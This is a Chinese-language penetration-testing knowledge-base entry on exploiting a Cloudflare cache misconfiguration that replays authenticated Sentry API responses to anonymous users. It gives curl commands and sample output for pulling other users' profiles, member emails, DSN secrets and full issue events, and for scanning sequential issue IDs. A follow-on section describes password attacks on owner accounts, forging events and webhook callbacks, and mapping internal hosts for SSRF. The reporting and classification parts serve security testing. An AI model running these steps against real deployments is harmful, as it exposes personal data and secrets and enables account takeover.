# Sentry 前端域名被 Cloudflare 边缘缓存回放已鉴权 API 响应

## 0. 一句话机理

Sentry 的前端域名 CNAME → 第三方 CDN → Cloudflare，`/api/0/*` 被当成静态资源做 Cache Everything。
缓存键**只按 URL**（不含 Cookie / Authorization），因此某个已登录成员请求自己的 API 后，
个性化响应（本人档案、成员视角的 org 详情、成员名单、项目 DSN、issue 事件对象）被写进边缘缓存，
随后被回放给任何**不带任何 Cookie / Authorization** 的请求者。

响应头虽然带 `vary: Accept-Language, Cookie`，Cloudflare 实际并未按 Cookie 分键 ——
这正是可利用点，也是很多「看起来有 Vary 所以安全」的误判来源。

## 1. 前置条件

- 目标 Sentry 域名公网可达；`/api/0/` 返回 `{"version":"0"}`（Sentry REST API v0 指纹）。
- 该 URL 的缓存条目仍在边缘。本案例源站已 521（Cloudflare "Web Server Is Down"），
  但 `cf-cache-status: STALE` 的旧副本仍可被投递 —— 源站死了不代表证据死了。
- 不需要任何账号、会话、Cookie、Authorization。
- CF 缓存按 PoP 分片：同一 URL 在部分 PoP 是 521，在持有该条目的 PoP 才是 200 STALE
  （看 `cf-ray` 后缀，如 -HKG / -DAC / -GRU / -QRO）。必须重试并记录命中 PoP。

## 2. 三步判据（缺一不可）

### 2.1 指纹

```bash
curl -s -D - https://<SENTRY_HOST>/api/0/
# 200，body: {"version":"0"}
```

### 2.2 身份回放（决定性证据）

```bash
curl -s -D - https://<SENTRY_HOST>/api/0/auth/ -o auth_me.json
```

```
HTTP/2 200
cf-cache-status: STALE
vary: Accept-Language, Cookie
server: cloudflare
---
{"id":"<别人的成员ID>","name":"<用户名>","username":"<邮箱>","email":"<邮箱>",
 "isActive":true,"hasPasswordAuth":true,"isManaged":false,
 "dateJoined":"...","lastLogin":"...","has2fa":false,"isSuperuser":false,
 "isStaff":false,"permissions":[],"authenticators":[]}
```

拿到的是**另一个人**的完整档案，而不是 401/302 —— 这就是跨用户投递。

### 2.3 反证：200 来自边缘，不是应用层匿名放行

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://<SENTRY_HOST>/api/0/auth/?x=1'
# 521 16   ← 缓存键变了 → 回源 → 源站不可达（本案例未缓存 URL 返回 965B CF 521 页）
```

加任意 query（`?x=1` / `?_=<rand>`）会改变缓存键，若立刻退化成 **521**（16B 或 965B CF 页）
或 403/401，就说明原来的 200 100% 由 Cloudflare 缓存投递，与「应用层未鉴权」无关。

补充对照：同路径的 POST（`POST /api/0/organizations/<ORG>/members/`）、
任意随机路径、任意随机 org slug 均为 521 —— 失败同档，说明不是应用层的鉴权分档造成的差异。

## 3. 可读面清单（按证据价值排序）

| 端点（无 Cookie 直取） | 体积 | 内容 | 证据价值 |
|---|---|---|---|
| `GET /api/0/auth/` | ~900B | 已登录成员档案：id / email / hasPasswordAuth / has2fa / isSuperuser / lastLogin | 跨用户回放的铁证 + 口令验证画像 |
| `GET /api/0/organizations/<ORG>/` | ~174KB | org 全量配置；含 `"role":"member"`、`"orgRole":"member"`、`openMembership`、`allowJoinRequests` | 证明是成员视角的个性化快照 |
| `GET /api/0/organizations/<ORG>/members/?per_page=100` | ~105KB | 100 条成员记录，含 owner 真实邮箱、`hasPasswordAuth`、`isSuperuser` | 人员 PII + 后台接管候选账号 |
| `GET /api/0/projects/<ORG>/<PROJECT>/keys/` | ~1.3KB | DSN `public` + `secret` | 凭据类：DSN secret 可向 Sentry 上报伪造事件 |
| `GET /api/0/organizations/<ORG>/teams/`、`projects/`、`sentry-apps/` | 不定 | 团队/项目结构与 Internal Integration（webhook URL / 事件订阅） | 内网拓扑、集成面 |
| `GET /api/0/projects/<ORG>/<SLUG>/issues/` | ~140KB | 历史 issue 列表与 metadata | 异常/业务信息泄露 |
| `GET /api/0/issues/<ISSUE_ID>/events/latest/` | 3–8KB | 完整 event 对象：exception / request.url+headers / breadcrumbs / tags / stack absPath | **内网拓扑与真实请求上下文**（见第 7 节） |
| `GET /api/0/organizations/` | ~1.6KB | 组织列表（单租户部署时确认只有 1 个 org） | 租户边界判定 |

## 4. 后续利用（从只读到写）

1. 用 `members/` 里的 owner 邮箱 + `hasPasswordAuth:true` 做口令侧验证（Sentry 登录页 `/auth/login/`）；
2. 用 DSN secret 走 `POST /api/1/store/` 打进伪造事件，作为**写入**证据（需 key 存活的 DSN）；
3. `sentry-apps/` 里的 Internal Integration 若带 webhook secret，可直接伪造 Sentry 事件回调打内部集成端；
4. `events/latest/` 里的 `stacktrace.frames[].absPath` / `tags` 常直接带内部后端域名、IP:PORT、分支名 —— 转入内网拓扑测绘与 SSRF 编目。

## 5. 失败时的常见原因（别误报）

| 现象 | 含义 | 处置 |
|---|---|---|
| 200 但 `cf-cache-status: MISS/validate control/DYNAMIC` | 未走进缓存 | 换其他 `/api/0/*` 路由；或等待有人访问过一次 |
| 401 / 302 到 `/auth/login/` | 该实例确实做了应用层鉴权，且未缓存 | 转查「应用层 /api/0/ 非预期」路线（kb 1371） |
| 全站 521 / 522 | 源站挂了且没有 STALE 副本 | 缓存已过期/被清除，换同族另一域名或等 STALE 复活 |
| 加 query 也 200 | 缓存规则是 Ignore Query String，同样中招，但需换别的反证手段（如加 Cookie 看是否仍回放同一人，或换 PoP 对照） | 记录规则类型 |
| 命中缓存但返回的是自己的匿名态（无 id） | 缓存的是匿名响应，价值低 | 只记 info-expose 低危，不算跨用户 |
| 同一 URL 一半 PoP 200、一半 521 | 正常现象：CF 按 PoP 分片缓存 | 循环重试并按 cf-ray 记录命中 PoP，别因为几次 521 就放弃 |

## 6. 归类提醒

- **本条目** = 边缘缓存跨用户投递（infra 层），根因在 CDN 缓存键。
- 「应用层 `/api/0/` 完全非预期」是另一条（kb 1371，/api/0/organizations/ 匿名 200、severity high），
  两者在同一主机上可同时成立，但修复面完全不同：前者改缓存规则/加 `Set-Cookie`/`no-store`，后者改鉴权中间件。
- 加 `?x=1` 的 521 差分是区分两者的唯一硬判据，报告里必须贴。

## 7. 事件级扩展：`/api/0/issues/{id}/events/latest/` 回放完整 event 对象

同一条缓存规则下，**事件详情接口**也被缓存回放，泄露面从「成员/组织元数据」扩到「单条事件的完整负载」。这条路线与 finding#166 同根因，但证据价值更高：它能直接吐出内部后端地址与内网段。

### 7.1 请求

```bash
curl -s -D h -o ev.body \
  -H 'Accept: application/json' \
  -H 'Accept-Encoding: identity' \
  -A "<浏览器UA>" \
  'https://<SENTRY_HOST>/api/0/issues/<ISSUE_ID>/events/latest/'
```

- `Accept-Encoding: identity` 提高命中率（避免压缩变体不同导致的缓存/回放差异）。
- 零 Cookie、零 Authorization。
- 单个 ISSUE_ID 失败不要紧：issue id 是连续小整数，**扫一段 id 区间**（本案例 43460–43492 内命中 43471/42614/43492）。

### 7.2 判据

```
HTTP/2 200
cf-cache-status: STALE
cf-ray: <...>-HKG
content-length: 3140
```

body 里出现下列任一结构即为事件级泄露：

```
{"groupID":"43471","eventID":"...","tags":[{"key":"user","value":"ip:<EXTERNAL_IP>"}],
 "entries":[
   {"type":"exception","data":{"values":[{"type":"PentestFinding",
     "value":"... internal backend at <INTERNAL_IP>:3000, <INTERNAL_SUBNET>.x subnet mapped",
     "stacktrace":{"frames":[{"absPath":"http://<INTERNAL_IP>:3000/api/health",
                               "filename":"/findings.js","function":"report"}]}}]}}]}
```

- `entries[type=exception].data.values[].value` 与 `stacktrace.frames[].absPath` 常直接写死内部后端 URL / IP:PORT / 内网段 —— 相当于免费的内网资产测绘。
- `entries[type=request].data` 给出被采集请求的 `url`、`headers`（含 Referer、User-Agent）、`cookies`（Sentry 默认对 Referer/cookie 做脱敏，实际多为 `[Filtered]` / 空数组）。
- `entries[type=breadcrumbs]` 给出该用户在被采集页面上的全部前端 API 调用序列（本案例 8 条 `/api/0/assistant/`、`/api/0/internal/health/`、`/api/0/organizations/<ORG>/projects/` 等 401 fetch），可直接推导后台前端路由与权限面。

### 7.3 事件级取证要点

1. 同一 event 的 `content-length` 与 `age` 头要记（本案例 age=282437 秒，说明是 3 天前的旧副本，进一步证明来自边缘）。
2. 换 ISSUE_ID 时缓存命中率不同，需对每个 id 多次重试、按 cf-ray 记录 PoP。
3. 阴性对照必须和成员级一起贴：`/api/0/issues/<未缓存ID>/events/`、`/api/0/projects/<ORG>/internal/events/`、以及已命中 URL 加随机 query，全部 521 / 965B「Error 521: Web server is down」。

### 7.4 本案例读到的落点（复核时可直接比对）

- 单组织部署：`GET /api/0/organizations/` → 200 STALE，仅 `{"id":"1","slug":"sentry","name":"Sentry","require2FA":false,"requireEmailVerification":false,"links":{"organizationUrl":"https://sentry-saas-prod.<domain>"}}`。
- `/api/0/organizations/sentry/users/` → 200 但 body `[]`（成员接口与 users 接口可读面不同，别把空数组当失败）。
- 未拿到：Bearer / JWT / Cookie / JWT_SECRET / DATABASE_URL 明文。事件级泄露的是**内网拓扑与请求上下文**，不是凭据；定性按 info-expose medium，别写成 RCE。